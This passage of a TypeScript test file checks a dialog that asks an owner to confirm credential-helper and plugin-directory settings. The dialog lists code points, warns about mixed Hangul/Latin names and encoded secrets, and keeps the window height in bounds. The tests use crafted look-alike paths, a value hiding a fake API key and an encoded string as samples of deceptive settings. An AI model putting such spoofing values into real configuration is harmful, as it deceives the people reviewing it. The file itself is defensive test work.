  const syllables = (count: number) => Array.from({ length: count }, (_unused, index) => String.fromCodePoint(0xac00 + index)).join('');
  const listed = (count: number) => Array.from({ length: count }, (_unused, index) => `${String.fromCodePoint(0xac00 + index)} U+${(0xac00 + index).toString(16).toUpperCase()}`).join(', ');
  const valueLineFor = (value: string) => codePointLines(helperDialog(`/opt/${value}`)).map((line) => line.text);
  assert.deepEqual(valueLineFor(''), []);
  assert.deepEqual(valueLineFor(syllables(1)), [`${CODE_POINTS} ${listed(1)}`]);
  assert.deepEqual(valueLineFor(syllables(16)), [`${CODE_POINTS} ${listed(16)}`]);
  assert.deepEqual(valueLineFor(syllables(17)), [`${CODE_POINTS} ${listed(16)}, and 1 more`]);
  assert.deepEqual(valueLineFor(syllables(40) + syllables(40)), [`${CODE_POINTS} ${listed(16)}, and 24 more`]);
  assert.deepEqual(valueLineFor(`${'가'.repeat(30)}x가`), [`${CODE_POINTS} ${listed(1)}`]);
});

test('a refused value lists the code points of what it shows, so a hidden credential adds none, and a value too long to review lists only the path', () => {
  const refused = credentialHelperDialog({ file: '/Users/한/.claude/settings.json', key: 'apiKeyHelper', value: `/opt/글 ${fakeAnthropicKey('api03', 'AbC_dEf', '123xyz')}` });
  assert.equal(refused.pinnable, false);
  assert.deepEqual(codePointLines(refused).map((line) => line.text), [`${CODE_POINTS} 한 U+D55C`, `${CODE_POINTS} 글 U+AE00`]);
  const tooLong = credentialHelperDialog({ file: '/Users/한/.claude/settings.json', key: 'apiKeyHelper', value: '글'.repeat(1025) });
  assert.deepEqual(codePointLines(tooLong).map((line) => line.text), [`${CODE_POINTS} 한 U+D55C`]);
});

test('the window height counts each code point line; in the worst case, every warning line and both code point lists in full, the estimate stays under the maximum, so nothing the owner must read starts below the window', () => {
  const korean = '/Users/\uc0ac\uc6a9\uc790/\ud504\ub85c\uc81d\ud2b8/\ud55c\uae00 \ud3f4\ub354/\ubcf4\uace0\uc11c \ubaa8\uc74c/.claude/settings.json';
  const withLine = credentialHelperDialog({ file: korean, key: 'apiKeyHelper', value: '/bin/helper' });
  const withoutLines = (dialog: OwnerDialog) => ({ ...dialog.options, blocks: dialog.options.blocks.filter((block) => block.kind !== 'codePoints') });
  assert.equal(codePointLines(withLine).length, 1);
  assert.equal(ownerWindowHeight(withLine.options) - ownerWindowHeight(withoutLines(withLine)), 3 * 16);

  const syllables = (count: number, from: number) => Array.from({ length: count }, (_unused, index) => String.fromCodePoint(from + index)).join('');
  const worstFile = `/Users/\u3163\t/.\ub514aude/${syllables(17, 0xac00)}/${'x'.repeat(300)}/settings.json`;
  const worstValue = ` /b\u00efn/\ub514aude QUJDREVG/0hJSktMTU5PUFFSU1RVVldYWVo0NTY3ODk= ${syllables(17, 0xb000)} ${'y'.repeat(2000)}`.slice(0, 1024);
  const warnings = [
    'The file path contains unusual characters (shown escaped).',
    'A name mixes Hangul and Latin letters. Read it letter by letter.',
    'The value is longer than the box shows. Scroll the value to read all of it before you confirm.',
    'Contains non-ASCII characters (shown escaped). Check the path carefully.',
    'Starts or ends with a space (shown escaped).',
    'Contains a long encoded string that may be a secret.',
  ];
  for (const [dialog, height] of [
    [credentialHelperDialog({ file: worstFile, key: 'apiKeyHelper', value: worstValue }), 796],
    [pluginDirsDialog({ file: worstFile, value: worstValue }), 791],
  ] as const) {
    assert.equal(dialog.pinnable, true);
    assert.deepEqual(textOf(dialog).split('\n').slice(0, warnings.length), warnings);
    assert.deepEqual(codePointLines(dialog).map((line) => line.text.match(/, and (\d+) more$/)?.[1]), ['4', '3']);
    assert.equal(ownerWindowHeight(withoutLines(dialog)), height - 2 * 4 * 16);
    assert.equal(ownerWindowHeight(dialog.options), height);
    assert.ok(height < OWNER_WINDOW_MAX_HEIGHT, `${height} px is under the ${OWNER_WINDOW_MAX_HEIGHT} px maximum, so the window is not cut and every block is within its height`);
  }
});
